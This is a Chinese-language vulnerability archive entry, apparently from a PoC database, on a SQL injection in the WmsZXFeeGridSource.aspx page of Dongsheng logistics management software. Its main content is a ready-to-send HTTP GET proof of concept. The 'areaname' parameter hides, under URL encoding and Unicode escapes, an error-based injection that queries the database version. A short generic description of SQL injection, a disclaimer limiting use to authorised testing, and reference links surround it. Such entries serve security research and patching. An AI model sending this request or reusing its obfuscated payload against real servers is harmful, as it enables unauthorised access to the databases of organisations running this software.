---
title: 东胜物流软件 WmsZXFeeGridSource.aspx SQL注入漏洞
cve: ''
severity: 高危
type: SQL注入
vendor: 东胜
product: 东胜物流管理软件
published: '2025-07-11 16:48:04'
poc: Public
language: http
source: https://stack.chaitin.com/vuldb/detail/6da06ef3-7399-4c21-932c-43888cbe6194
biupoc_url: https://poc.biu.life/ti/jLRcoF0zl3hEywHStUMsYa51hApJRxnHuKR4zrLJYwJJcDXGz_HfYuebZKbtkE15K0VUEshgaANxeeGNNS6zeEugmNuka2vy9YLqB6U5oa_5KNEhmA
references:
- https://mrxn.net/jswz/dongsheng-WmsZXFeeGridSource-sqli.html
- https://github.com/Mr-xn/Penetration_Testing_POC
- https://adg.csdn.net/694cfdbb5b9f5f31781ac04d.html
- https://zhuanlan.zhihu.com/p/1932214870562047555
- https://kk12-30.github.io/2025hvv/
- https://github.com/eeeeeeeeee-code/POC
- https://cn-sec.com/archives/tag/%E4%B8%9C%E8%83%9C%E7%89%A9%E6%B5%81%E8%BD%AF%E4%BB%B6
- https://starmap.dbappsecurity.com.cn/info/7130
---

# 东胜物流软件 WmsZXFeeGridSource.aspx SQL注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/jLRcoF0zl3hEywHStUMsYa51hApJRxnHuKR4zrLJYwJJcDXGz_HfYuebZKbtkE15K0VUEshgaANxeeGNNS6zeEugmNuka2vy9YLqB6U5oa_5KNEhmA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：SQL注入
- **影响产品**：东胜物流管理软件
- **收录日期**：2025-07-11 16:48:04
- **PoC 状态**：Public

## 描述

SQL注入漏洞是指攻击者通过在Web应用程序的输入字段中插入恶意SQL代码，从而绕过应用程序的安全措施，直接对数据库执行非法操作。这种漏洞通常发生在应用程序未对用户输入进行充分验证和过滤的情况下，使得攻击者能够获取、修改或删除数据库中的数据，甚至可能执行服务器上的任意代码。

## PoC

```http
GET /WMS_ZX/WmsZXFeeGridSource.aspx?
areaname=%20%20%20%20%5c%75%30%30%33%31%5c%75%30%30%32%37%5c%75%30%30%36%31%5c%75%30%30%
36%65%5c%75%30%30%36%34%5c%75%30%30%32%30%5c%75%30%30%33%31%5c%75%30%30%33%63%5c%75%30%3
0%34%30%5c%75%30%30%34%30%5c%75%30%30%35%36%5c%75%30%30%34%35%5c%75%30%30%35%32%5c%75%30
%30%35%33%5c%75%30%30%34%39%5c%75%30%30%34%66%5c%75%30%30%34%65%5c%75%30%30%32%64%5c%75%
30%30%32%64%20%20%20%20&read=%20%20%20%20areaname%20%20%20%20 HTTP/1.1
```

独立文件：[`pocs/2025/2025_东胜物流软件-wmszxfeegridsource-aspx-sql注入漏洞.http`](../../pocs/2025/2025_东胜物流软件-wmszxfeegridsource-aspx-sql注入漏洞.http)


## 参考链接

- 来源：https://stack.chaitin.com/vuldb/detail/6da06ef3-7399-4c21-932c-43888cbe6194
- https://mrxn.net/jswz/dongsheng-WmsZXFeeGridSource-sqli.html
- https://github.com/Mr-xn/Penetration_Testing_POC
- https://adg.csdn.net/694cfdbb5b9f5f31781ac04d.html
- https://zhuanlan.zhihu.com/p/1932214870562047555
- https://kk12-30.github.io/2025hvv/
- https://github.com/eeeeeeeeee-code/POC
- https://cn-sec.com/archives/tag/%E4%B8%9C%E8%83%9C%E7%89%A9%E6%B5%81%E8%BD%AF%E4%BB%B6
- https://starmap.dbappsecurity.com.cn/info/7130
